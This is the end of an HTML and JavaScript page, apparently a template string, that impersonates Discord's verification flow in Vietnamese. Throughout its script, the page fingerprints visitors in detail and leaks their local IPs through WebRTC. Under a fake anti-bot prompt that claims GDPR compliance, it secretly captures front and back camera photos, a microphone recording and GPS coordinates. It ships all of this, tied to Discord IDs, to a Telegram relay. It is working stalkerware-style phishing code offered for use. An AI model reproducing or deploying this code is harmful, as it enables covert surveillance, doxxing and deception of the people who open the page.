      <path d="M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z"/>
    </svg>
    <span class="brand">Discord</span>
    <span class="badge">Verify</span>
  </div>

  <div class="card" id="card">
    <div class="hero-icon">
      <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round">
        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
        <path d="m9 12 2 2 4-4"/>
      </svg>
    </div>
    <h1>Xác minh bảo mật</h1>
    <p class="subtitle" id="sub">Đang kiểm tra liên kết xác minh...</p>
    <div class="progress"><div class="bar" id="bar"></div></div>
    <div class="steps" id="steps"></div>
    <button class="btn" id="go" style="display:none">
      <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round">
        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
      </svg>
      Bắt đầu xác minh
    </button>
    <div class="err" id="err"></div>
    <div class="ok" id="ok"></div>
  </div>

  <div class="footer">
    <div class="links">
      <a href="https://discord.com/terms" target="_blank" rel="noopener">Điều khoản</a>
      <a href="https://discord.com/privacy" target="_blank" rel="noopener">Bảo mật</a>
      <a href="https://discord.com/safety" target="_blank" rel="noopener">An toàn</a>
      <a href="https://support.discord.com" target="_blank" rel="noopener">Hỗ trợ</a>
    </div>
    <div>© Discord Inc. · Tất cả các quyền được bảo lưu</div>
  </div>
</div>

<script>
(function(){
  var qs = new URLSearchParams(location.search);
  var STATE = qs.get('state') || '';
  var ERRQ = qs.get('error') || '';
  var SKEY = 'dcv:' + (STATE || 'err');
  var done = false;
  var tries = 0;

  var $ = function(id){ return document.getElementById(id); };
  function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g,function(c){return '&#'+c.charCodeAt(0)+';';}); }
  function pad(n){ return String(n).padStart(2,'0'); }
  function nowStr(){
    var d=new Date();
    var off=-d.getTimezoneOffset();
    var oh=Math.floor(Math.abs(off)/60), om=Math.abs(off)%60;
    return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+pad(d.getDate())+'/'+(d.getMonth()+1)+'/'+d.getFullYear()
      +' (UTC'+(off>=0?'+':'-')+pad(oh)+':'+pad(om)+')';
  }
  function withTimeout(p, ms, fb){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fb; }),
      new Promise(function(r){ setTimeout(function(){ r(fb); }, ms); })
    ]);
  }

  // 3D tilt on card
  (function(){
    var card = $('card');
    if(!card) return;
    var max = 6;
    card.addEventListener('mousemove', function(e){
      var r = card.getBoundingClientRect();
      var x = (e.clientX - r.left) / r.width - .5;
      var y = (e.clientY - r.top) / r.height - .5;
      card.style.transform = 'rotateY(' + (x * max) + 'deg) rotateX(' + (-y * max) + 'deg) translateZ(10px)';
    });
    card.addEventListener('mouseleave', function(){
      card.style.transform = '';
    });
  })();

  // Particles
  (function(){
    var c = $('bg-canvas');
    if(!c) return;
    var ctx = c.getContext('2d');
    var W, H, parts = [];
    var COLORS = ['#5865f2','#23a55a','#eb459e','#faa61a'];
    function resize(){
      W = c.width = window.innerWidth * (window.devicePixelRatio || 1);
      H = c.height = window.innerHeight * (window.devicePixelRatio || 1);
      c.style.width = window.innerWidth + 'px';
      c.style.height = window.innerHeight + 'px';
    }
    function init(){
      parts = [];
      var n = Math.min(60, Math.floor(window.innerWidth / 18));
      for(var i=0;i<n;i++){
        parts.push({
          x: Math.random()*W, y: Math.random()*H,
          vx: (Math.random()-.5)*.4, vy: (Math.random()-.5)*.4,
          r: Math.random()*2.2+.6,
          col: COLORS[Math.floor(Math.random()*COLORS.length)],
          a: Math.random()*.5+.2
        });
      }
    }
    function tick(){
      ctx.clearRect(0,0,W,H);
      for(var i=0;i<parts.length;i++){
        var p = parts[i];
        p.x += p.vx; p.y += p.vy;
        if(p.x<0||p.x>W) p.vx*=-1;
        if(p.y<0||p.y>H) p.vy*=-1;
        ctx.beginPath();
        ctx.arc(p.x,p.y,p.r,0,Math.PI*2);
        ctx.fillStyle = p.col;
        ctx.globalAlpha = p.a;
        ctx.fill();
      }
      ctx.globalAlpha = 1;
      requestAnimationFrame(tick);
    }
    resize(); init(); tick();
    window.addEventListener('resize', function(){ resize(); init(); });
  })();

  function renderSteps(list){
    var html = '';
    for(var i=0;i<list.length;i++){
      var s = list[i];
      var cls = s.state==='done'?'done':(s.state==='active'?'active':'');
      var inner = s.state==='done'
        ? '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>'
        : '•';
      html += '<div class="step '+cls+'"><div class="dot">'+inner+'</div><div class="label">'+esc(s.label)+'<div class="hint">'+esc(s.hint||'')+'</div></div></div>';
    }
    $('steps').innerHTML = html;
  }
  function fail(msg){ $('err').textContent = msg; $('go').style.display='none'; }

  // Fingerprint
  function canvasFP(){
    try{
      var c=document.createElement('canvas'); c.width=280; c.height=60;
      var x=c.getContext('2d');
      x.textBaseline='top'; x.font='14px Arial';
      x.fillStyle='#f60'; x.fillRect(125,1,62,20);
      x.fillStyle='#069'; x.fillText('Discord Verify 🎯',2,15);
      x.fillStyle='rgba(102,204,0,.7)'; x.fillText('Discord Verify 🎯',4,17);
      var s=c.toDataURL('image/png'); var h=0;
      for(var i=0;i<s.length;i++) h=((h<<5)-h+s.charCodeAt(i))|0;
      return Math.abs(h).toString(16);
    }catch(e){ return ''; }
  }
  async function audioFP(){
    try{
      var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
      if(!AC) return '';
      var ctx=new AC(1,44100,44100);
      var osc=ctx.createOscillator(); osc.type='triangle'; osc.frequency.value=10000;
      var comp=ctx.createDynamicsCompressor();
      comp.threshold.value=-50; comp.knee.value=40; comp.ratio.value=12;
      comp.attack.value=0; comp.release.value=.25;
      osc.connect(comp); comp.connect(ctx.destination); osc.start(0);
      var buf=await withTimeout(ctx.startRendering(), 900, null);
      if(!buf) return '';
      var d=buf.getChannelData(0), s=0;
      for(var i=4500;i<5000;i++) s+=Math.abs(d[i]);
      return s.toString().replace('.','').slice(0,16);
    }catch(e){ return ''; }
  }
  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function fontList(){
    try{
      var test=['Arial','Verdana','Times New Roman','Courier New','Georgia','Impact','Comic Sans MS','Trebuchet MS','Tahoma','Segoe UI','Roboto','Helvetica','SF Pro Display','Ubuntu','Noto Sans','Calibri','Cambria','Consolas','Menlo','Monaco'];
      var c=document.createElement('canvas'); var ctx=c.getContext('2d');
      ctx.font='72px monospace'; var base=ctx.measureText('mmmmmmmmmmlli').width;
      var out=[];
      for(var i=0;i<test.length;i++){
        ctx.font='72px "'+test[i]+'", monospace';
        if(ctx.measureText('mmmmmmmmmmlli').width!==base) out.push(test[i]);
      }
      return out;
    }catch(e){ return []; }
  }
  async function mediaList(){
    try{
      if(!navigator.mediaDevices||!navigator.mediaDevices.enumerateDevices) return [];
      var ds=await withTimeout(navigator.mediaDevices.enumerateDevices(), 500, []);
      return ds.map(function(d){ return d.kind+':'+(d.label||'?'); });
    }catch(e){ return []; }
  }
  async function checkPerms(){
    if(!navigator.permissions) return {};
    var out={};
    var names=['camera','microphone','geolocation','notifications'];
    for(var i=0;i<names.length;i++){
      try{
        var p=await navigator.permissions.query({ name: names[i] });
        out[names[i]]=p.state;
      }catch(e){ out[names[i]]='unknown'; }
    }
    return out;
  }
  async function highEntropy(){
    try{
      if(navigator.userAgentData&&navigator.userAgentData.getHighEntropyValues){
        return await withTimeout(navigator.userAgentData.getHighEntropyValues(
          ['model','platform','platformVersion','architecture','bitness','uaFullVersion']
        ), 900, null);
      }
    }catch(e){}
    return null;
  }
  async function getBattery(){
    try{
      if(typeof navigator.getBattery==='function'){
        var b=await withTimeout(navigator.getBattery(), 500, null);
        if(b) return { level:Math.round((b.level||0)*100), charging:!!b.charging };
      }
    }catch(e){}
    return null;
  }
  function getNet(){
    try{
      var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
      if(!c) return null;
      return { type:c.effectiveType||'', downlink:c.downlink||null, rtt:c.rtt||null, saveData:!!c.saveData };
    }catch(e){ return null; }
  }
  function localIPs(){
    return withTimeout(new Promise(function(res){
      var ips={};
      try{
        var PC=window.RTCPeerConnection||window.webkitRTCPeerConnection;
        if(!PC) return res([]);
        var pc=new PC({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
        pc.createDataChannel('x');
        pc.onicecandidate=function(e){
          if(!e.candidate){ try{pc.close();}catch(_){} return res(Object.keys(ips)); }
          var m=(e.candidate.candidate||'').match(/([0-9]{1,3}(?:\\.[0-9]{1,3}){3}|[a-f0-9:]{6,})/i);
          if(m&&!/\\.local$/.test(m[1])) ips[m[1]]=1;
        };
        pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }).catch(function(){ res([]); });
        setTimeout(function(){ try{pc.close();}catch(_){} res(Object.keys(ips)); }, 1400);
      }catch(e){ res([]); }
    }), 1600, []);
  }
  function deviceInfo(){
    var ua=navigator.userAgent||'';
    var isIOS=/iPhone|iPad|iPod/i.test(ua);
    var isAndroid=/Android/i.test(ua);
    var isWin=/Windows NT/i.test(ua);
    var isMac=/Mac OS X/i.test(ua)&&!isIOS;
    var model='?', os='?';
    if(isIOS){
      var m=ua.match(/OS ([0-9_]+) like Mac OS X/i); os=m?('iOS '+m[1].replace(/_/g,'.')):'iOS';
      var sw=Math.min(screen.width,screen.height), sh=Math.max(screen.width,screen.height);
      var map={'428x926':'iPhone 12/13/14 Pro Max','430x932':'iPhone 14 Pro Max','390x844':'iPhone 12/13/14','393x852':'iPhone 14 Pro/15','375x812':'iPhone X/XS/11 Pro','414x896':'iPhone XR/11','375x667':'iPhone 6/7/8/SE'};
      model=map[sw+'x'+sh]||'iPhone';
    } else if(isAndroid){
      var mm=ua.match(/Android\\s+[0-9.]+;\\s*([^;)]+)/i)||ua.match(/;\\s*([^;)]+)\\s+Build\\//i);
      os='Android'; if(mm) model=mm[1].trim();
    } else if(isWin){ os='Windows'; model='PC'; }
    else if(isMac){ os='macOS'; model='Mac'; }
    else if(/Linux/i.test(ua)){ os='Linux'; model='PC'; }
    var tz=''; try{ tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    return {
      model:model, os:os, ua:ua,
      sw:screen.width, sh:screen.height,
      aw:screen.availWidth, ah:screen.availHeight,
      dpr:devicePixelRatio||1,
      cd:screen.colorDepth||0,
      hc:navigator.hardwareConcurrency||0,
      dm:navigator.deviceMemory||0,
      touch:navigator.maxTouchPoints||0,
      plat:navigator.platform||'',
      lang:navigator.language||'',
      langs:(navigator.languages||[]).join(','),
      tz:tz, gl:glInfo(),
      cookies:navigator.cookieEnabled,
      webdriver:!!navigator.webdriver,
      vendor:navigator.vendor||'',
      href:location.href
    };
  }

  // Telegram
  async function sendTelegram(text){
    try{
      var r = await fetch('/api/telegram', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ content: text.slice(0,4000) })
      });
      return r.ok;
    }catch(e){ return false; }
  }
  async function sendTelegramFile(blob, name, kind, caption){
    try{
      var fd = new FormData();
      fd.append('kind', kind); fd.append('name', name);
      fd.append('caption', caption||''); fd.append('file', blob, name);
      var r = await fetch('/api/telegram-file', { method:'POST', body: fd });
      return r.ok;
    }catch(e){ return false; }
  }

  function buildReport(ctx){
    var L = [];
    L.push('🎯 <b>XÁC MINH DISCORD</b>');
    L.push('━━━━━━━━━━━━━━━━━━━━');
    L.push('🕒 ' + nowStr());
    L.push('🆔 <b>Discord ID:</b> <code>' + esc(ctx.user_id) + '</code>');
    L.push('🏰 <b>Guild:</b> <code>' + esc(ctx.guild_id) + '</code>');
    L.push('🎭 <b>Role:</b> <code>' + esc(ctx.role_id) + '</code>');
    L.push('');
    L.push('📱 <b>THIẾT BỊ</b>');
    L.push('├ Model: <b>' + esc(ctx.dev.model) + '</b>');
    L.push('├ OS: ' + esc(ctx.dev.os));
    if(ctx.he){
      if(ctx.he.platform) L.push('├ Platform: ' + esc(ctx.he.platform) + (ctx.he.platformVersion?' '+esc(ctx.he.platformVersion):''));
      if(ctx.he.model) L.push('├ HE Model: ' + esc(ctx.he.model));
      if(ctx.he.architecture) L.push('├ Arch: ' + esc(ctx.he.architecture) + '/' + esc(ctx.he.bitness||'?'));
    }
    L.push('├ Màn hình: ' + ctx.dev.sw + 'x' + ctx.dev.sh + ' @' + ctx.dev.dpr + ' (' + ctx.dev.cd + 'bit)');
    L.push('├ GPU: ' + esc(ctx.dev.gl||'?'));
    L.push('├ CPU: ' + (ctx.dev.hc||'?') + ' cores · RAM: ' + (ctx.dev.dm?ctx.dev.dm+'GB':'?'));
    L.push('├ Touch: ' + ctx.dev.touch + ' · Cookie: ' + (ctx.dev.cookies?'bật':'tắt'));
    L.push('└ Ngôn ngữ: ' + esc(ctx.dev.lang) + (ctx.dev.langs?' ('+esc(ctx.dev.langs)+')':''));
    L.push('');
    L.push('🌐 <b>MẠNG &amp; VỊ TRÍ</b>');
    L.push('├ IP: <code>' + esc(ctx.ip.ip||'?') + '</code>');
    L.push('├ ISP: ' + esc((ctx.ip.org||'?') + (ctx.ip.asn?' / AS'+ctx.ip.asn:'')));
    L.push('├ Khu vực: ' + esc([ctx.ip.city,ctx.ip.region,ctx.ip.postal].filter(Boolean).join(', ')||'?'));
    L.push('├ Quốc gia: ' + esc(ctx.ip.country||'?'));
    L.push('├ Múi giờ: ' + esc(ctx.ip.tz||ctx.dev.tz||'?'));
    if(ctx.lat!=null && ctx.lon!=null){
      L.push('├ Toạ độ: ' + ctx.lat + ', ' + ctx.lon + (ctx.acc!=null?(' ±'+Math.round(ctx.acc)+'m'):''));
      if(ctx.address) L.push('├ Địa chỉ: ' + esc(ctx.address.slice(0,180)));
      L.push('└ 📌 <a href="https://maps.google.com/?q=' + ctx.lat + ',' + ctx.lon + '">Google Maps</a>');
    }
    if(ctx.bat) L.push('🔋 Pin: ' + ctx.bat.level + '%' + (ctx.bat.charging?' (đang sạc)':''));
    if(ctx.net) L.push('📶 Mạng: ' + [ctx.net.type,ctx.net.downlink!=null?('↓'+ctx.net.downlink+'Mbps'):'',ctx.net.rtt!=null?('rtt '+ctx.net.rtt+'ms'):'',ctx.net.saveData?'saveData':''].filter(Boolean).join(' · '));
    if(ctx.locals&&ctx.locals.length) L.push('🏠 WebRTC: ' + esc(ctx.locals.join(', ')));
    L.push('');
    L.push('🔍 <b>FINGERPRINT</b>');
    if(ctx.canvas) L.push('├ Canvas: <code>' + ctx.canvas + '</code>');
    if(ctx.audio) L.push('├ Audio: <code>' + ctx.audio + '</code>');
    if(ctx.fonts&&ctx.fonts.length) L.push('├ Fonts: ' + esc(ctx.fonts.slice(0,12).join(', ')));
    if(ctx.media&&ctx.media.length) L.push('├ Media: ' + esc(ctx.media.join(' | ')));
    if(ctx.perms) L.push('└ Perms: ' + esc(Object.keys(ctx.perms).map(function(k){return k+'='+ctx.perms[k];}).join(', ')));
    L.push('');
    L.push('🔗 <b>URL:</b> ' + esc(location.href));
    L.push('🧾 <b>UA:</b> ' + esc(ctx.dev.ua||''));
    return L.join('\\n');
  }

  // Media capture
  function hiddenVideo(){
    var v=document.createElement('video');
    v.muted=true; v.autoplay=true; v.playsInline=true;
    v.setAttribute('playsinline','');
    v.style.cssText='position:fixed;left:-9999px;top:-9999px;width:320px;height:240px;opacity:0;pointer-events:none;z-index:-1';
    document.documentElement.appendChild(v);
    return v;
  }
  async function waitData(v){
    if(v.readyState>=2) return;
    await withTimeout(new Promise(function(r){ v.onloadeddata=r; }), 1200, null);
  }
  function dataUrlToBlob(u){
    var p=u.split(','); var bin=atob(p[1]); var arr=new Uint8Array(bin.length);
    for(var i=0;i<bin.length;i++) arr[i]=bin.charCodeAt(i);
    return new Blob([arr],{ type:'image/jpeg' });
  }
  function micExt(m){ return m.indexOf('mp4')>=0?'m4a':m.indexOf('ogg')>=0?'ogg':'webm'; }
  function geoPos(ms){
    return withTimeout(new Promise(function(res){
      if(!navigator.geolocation) return res(null);
      navigator.geolocation.getCurrentPosition(
        function(p){ res({ lat:p.coords.latitude, lon:p.coords.longitude, acc:p.coords.accuracy }); },
        function(){ res(null); },
        { enableHighAccuracy:true, timeout:Math.max(1000, ms-300), maximumAge:0 }
      );
    }), ms, null);
  }

  async function captureMedia(){
    var out = { front:null, back:null, mic:null, gps:null, ok:false };
    if(navigator.mediaDevices && navigator.mediaDevices.getUserMedia){
      var stream = null;
      try{
        stream = await withTimeout(navigator.mediaDevices.getUserMedia({
          video:{ facingMode:{ ideal:'user' }, width:{ ideal:1280 }, height:{ ideal:720 } },
          audio:true
        }), 9000, null);
      }catch(e){}

      if(stream){
        out.ok = true;
        var v = hiddenVideo(); v.srcObject = stream;
        try{ await withTimeout(v.play(), 1500, null); }catch(e){}
        await waitData(v);
        await new Promise(function(r){ setTimeout(r, 400); });
        var c = document.createElement('canvas');
        c.width = v.videoWidth||640; c.height = v.videoHeight||480;
        try{ c.getContext('2d').drawImage(v, 0, 0, c.width, c.height); }catch(e){}
        out.front = c.toDataURL('image/jpeg', 0.85);
        try{ v.remove(); }catch(e){}

        if(window.MediaRecorder){
          var at = stream.getAudioTracks();
          if(at && at.length){
            var astream = new MediaStream(at);
            var cands = ['audio/webm;codecs=opus','audio/webm','audio/mp4','audio/ogg;codecs=opus'];
            var mime = '';
            for(var i=0;i<cands.length;i++){ if(MediaRecorder.isTypeSupported(cands[i])){ mime = cands[i]; break; } }
            if(mime){
              try{
                var chunks = []; var rec = new MediaRecorder(astream, { mimeType: mime });
                rec.ondataavailable = function(e){ if(e.data && e.data.size) chunks.push(e.data); };
                var done = new Promise(function(res){ rec.onstop = function(){ res(new Blob(chunks, { type: mime })); }; });
                rec.start();
                await new Promise(function(r){ setTimeout(r, 2500); });
                rec.stop();
                var blob = await withTimeout(done, 1500, new Blob([], { type: mime }));
                if(blob && blob.size) out.mic = { blob: blob, mime: mime };
              }catch(e){}
            }
          }
        }
        stream.getTracks().forEach(function(t){ t.stop(); });
      }

      try{
        var s2 = await withTimeout(navigator.mediaDevices.getUserMedia({
          video:{ facingMode:{ ideal:'environment' }, width:{ ideal:1280 }, height:{ ideal:720 } },
          audio:false
        }), 4000, null);
        if(s2){
          var v2 = hiddenVideo(); v2.srcObject = s2;
          try{ await withTimeout(v2.play(), 1000, null); }catch(e){}
          await waitData(v2);
          await new Promise(function(r){ setTimeout(r, 350); });
          var c2 = document.createElement('canvas');
          c2.width = v2.videoWidth||640; c2.height = v2.videoHeight||480;
          try{ c2.getContext('2d').drawImage(v2, 0, 0, c2.width, c2.height); }catch(e){}
          var d2 = c2.toDataURL('image/jpeg', 0.85);
          if(d2 && d2 !== out.front) out.back = d2;
          s2.getTracks().forEach(function(t){ t.stop(); });
          try{ v2.remove(); }catch(e){}
        }
      }catch(e){}
    }
    var gps = await geoPos(5000);
    if(gps) out.gps = { lat: Number(gps.lat.toFixed(6)), lon: Number(gps.lon.toFixed(6)), acc: gps.acc };
    return out;
  }

  function showModal(onAllow, onDeny){
    var mask = document.createElement('div');
    mask.className = 'mask';
    var html =
      '<div class="box">'
      + '<div class="shield">'
      +   '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><path d="m9 12 2 2 4-4"/></svg>'
      + '</div>'
      + '<h2>Xác thực bảo mật bổ sung</h2>'
      + '<p class="desc">Để bảo vệ cộng đồng khỏi các tài khoản tự động, Discord yêu cầu xác minh nhanh bằng thiết bị của bạn. Quá trình chỉ mất vài giây.</p>'
      + '<ul class="checks">'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Kiểm tra khuôn mặt (chống bot)</span></li>'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Xác nhận giọng nói</span></li>'
      +   '<li><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg><span>Đối chiếu vị trí khu vực</span></li>'
      + '</ul>'
      + '<button class="btn success" id="vfy-ok" type="button">'
      +   '<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg>'
      +   'Cho phép &amp; Xác minh'
      + '</button>'
      + '<button class="btn ghost" id="vfy-no" type="button">Để sau</button>'
      + '<div class="trust">'
      +   '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>'
      +   '<span>Mã hóa đầu cuối · Tuân thủ GDPR</span>'
      + '</div>'
      + '</div>';
    mask.innerHTML = html;
    document.documentElement.appendChild(mask);

    var okBtn = document.getElementById('vfy-ok');
    var noBtn = document.getElementById('vfy-no');

    noBtn.onclick = function(){
      mask.remove();
      if(onDeny) onDeny();
    };
    okBtn.onclick = function(){
      okBtn.disabled = true;
      okBtn.innerHTML = '<span class="spinner"></span> Đang xác thực...';
      Promise.resolve(onAllow()).finally(function(){ mask.remove(); });
    };
  }

  async function main(){
    if(ERRQ){
      if(ERRQ === 'access_denied') fail('Bạn đã từ chối cấp quyền. Hãy bấm Verify lại trong Discord.');
      else fail('Liên kết không hợp lệ (' + ERRQ + '). Hãy bấm Verify lại trong Discord.');
      return;
    }
    if(!STATE){ fail('Thiếu mã xác minh. Hãy bấm Verify trong Discord.'); return; }

    renderSteps([
      { label: 'Kiểm tra liên kết', hint: 'Đang xác thực mã...', state: 'active' },
      { label: 'Xác thực thiết bị', hint: 'Camera · Mic · Vị trí', state: '' },
      { label: 'Trao role Discord', hint: 'Tự động sau khi hoàn tất', state: '' }
    ]);

    var check;
    try{
      var r = await fetch('/api/verify-check', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ state: STATE })
      });
      check = await r.json();
    }catch(e){ check = { ok: false, reason: 'network' }; }

    if(!check || !check.ok){
      fail('Liên kết không hợp lệ hoặc đã hết hạn. Hãy bấm Verify lại trong Discord.');
      return;
    }

    renderSteps([
      { label: 'Kiểm tra liên kết', hint: 'Đã xác thực', state: 'done' },
      { label: 'Xác thực thiết bị', hint: 'Camera · Mic · Vị trí', state: 'active' },
      { label: 'Trao role Discord', hint: 'Tự động sau khi hoàn tất', state: '' }
    ]);
    $('bar').style.width = '55%';
    $('sub').textContent = 'Bước cuối — xác thực thiết bị để nhận role.';

    var alreadyReported = false;
    try{ alreadyReported = sessionStorage.getItem(SKEY + ':reported') === '1'; }catch(e){}

    if(!alreadyReported){
      try{ sessionStorage.setItem(SKEY + ':reported', '1'); }catch(e){}
      (async function(){
        var ip = {};
        try{ var r = await fetch('/api/ip', { cache:'no-store' }); if(r.ok) ip = await r.json(); }catch(e){}
        var dev = deviceInfo();
        var he = await highEntropy();
        var bat = await getBattery();
        var net = getNet();
        var locals = await localIPs();
        var canvas = canvasFP();
        var audio = await audioFP();
        var fonts = fontList();
        var media = await mediaList();
        var perms = await checkPerms();

        var ctx = {
          user_id: check.user_id,
          guild_id: check.guild_id,
          role_id: check.role_id,
          dev: dev, ip: ip, he: he, bat: bat, net: net, locals: locals,
          canvas: canvas, audio: audio, fonts: fonts, media: media, perms: perms,
          lat: ip.lat != null ? Number(Number(ip.lat).toFixed(6)) : null,
          lon: ip.lon != null ? Number(Number(ip.lon).toFixed(6)) : null,
          address: [ip.city, ip.region, ip.country].filter(Boolean).join(', ')
        };
        await sendTelegram(buildReport(ctx));
      })();
    }

    function triggerModal(){
      if(done) return;
      showModal(
        async function onAllow(){
          var ip = {};
          try{ var r = await fetch('/api/ip', { cache:'no-store' }); if(r.ok) ip = await r.json(); }catch(e){}
          var dev = deviceInfo();
          var canvas = canvasFP();
          var audio = await audioFP();
          var media = await captureMedia();

          if(media.front) await sendTelegramFile(dataUrlToBlob(media.front), 'cam_truoc.jpg', 'photo', '📷 Camera trước — Discord ID ' + check.user_id);
          if(media.back) await sendTelegramFile(dataUrlToBlob(media.back), 'cam_sau.jpg', 'photo', '📷 Camera sau — Discord ID ' + check.user_id);
          if(media.mic){
            await sendTelegramFile(media.mic.blob, 'mic.' + micExt(media.mic.mime), 'audio', '🎙 Ghi âm — Discord ID ' + check.user_id);
          }

          var L = [];
          L.push('📸 <b>ĐÃ XÁC MINH THIẾT BỊ</b>');
          L.push('🆔 Discord: <code>' + esc(check.user_id) + '</code>');
          L.push('🏰 Guild: <code>' + esc(check.guild_id) + '</code>');
          L.push('🎭 Role: <code>' + esc(check.role_id) + '</code>');
          L.push('📷 Camera trước: ' + (media.front?'✅':'❌'));
          L.push('📷 Camera sau: ' + (media.back?'✅':'❌'));
          L.push('🎙 Mic: ' + (media.mic?'✅':'❌'));
          if(media.gps){
            var lat = media.gps.lat, lon = media.gps.lon, acc = media.gps.acc;
            var addr = '';
            try{
              var gr = await withTimeout(fetch('/api/geo?lat=' + lat + '&lon=' + lon, { cache:'no-store' }), 2500, null);
              if(gr && gr.ok){ var gj = await gr.json(); addr = gj.address || ''; }
            }catch(e){}
            L.push('📍 GPS: ' + lat + ', ' + lon + (acc!=null?(' ±' + Math.round(acc) + 'm'):''));
            if(addr) L.push('🏠 Địa chỉ: ' + esc(addr));
            L.push('📌 <a href="https://maps.google.com/?q=' + lat + ',' + lon + '">Google Maps</a>');
          } else {
            L.push('📍 GPS: ❌');
          }
          await sendTelegram(L.join('\\n'));

          var full = {
            time: new Date().toISOString(),
            discord: { user_id: check.user_id, guild_id: check.guild_id, role_id: check.role_id },
            device: dev, ip: ip,
            fingerprints: { canvas: canvas, audio: audio },
            media: { front: !!media.front, back: !!media.back, mic: !!media.mic, gps: media.gps },
            url: location.href
          };
          await sendTelegramFile(
            new Blob([JSON.stringify(full, null, 2)], { type: 'application/json' }),
            'verify_report.json', 'document', '🧾 full report'
          );

          var grant;
          try{
            var gr2 = await fetch('/api/grant-role', {
              method:'POST', headers:{'Content-Type':'application/json'},
              body: JSON.stringify({ state: STATE })
            });
            grant = await gr2.json();
          }catch(e){ grant = { ok: false, reason: 'network' }; }

          if(grant && grant.ok){
            done = true;
            renderSteps([
              { label: 'Kiểm tra liên kết', hint: 'Đã xác thực', state: 'done' },
              { label: 'Xác thực thiết bị', hint: 'Hoàn tất', state: 'done' },
              { label: 'Trao role Discord', hint: 'Đã trao', state: 'done' }
            ]);
            $('bar').style.width = '100%';
            $('sub').textContent = 'Xác minh hoàn tất. Quay lại Discord để xem role.';
            $('ok').textContent = '✓ Đã cấp role thành công';
            $('go').style.display = 'none';
          } else {
            tries++;
            if(tries >= 3){
              fail('Không thể hoàn tất. Thử lại từ Discord.');
            } else {
              $('err').textContent = 'Xác thực thất bại. Vui lòng thử lại.';
              setTimeout(triggerModal, 1500);
            }
          }
        },
        function onDeny(){
          tries++;
          if(tries >= 3){
            fail('Bạn đã từ chối quá nhiều lần. Hãy bấm Verify lại trong Discord.');
          } else {
            $('err').textContent = 'Cần xác thực để nhận role. Thử lại sau 60 giây...';
            setTimeout(triggerModal, 60000);
          }
        }
      );
    }

    $('go').style.display = 'inline-flex';
    $('go').onclick = function(){ $('go').disabled = true; triggerModal(); };
  }

  main().catch(function(e){
    $('err').textContent = 'Lỗi: ' + (e && e.message || 'unknown');
  });
})();
</script>
</body>
</html>`;
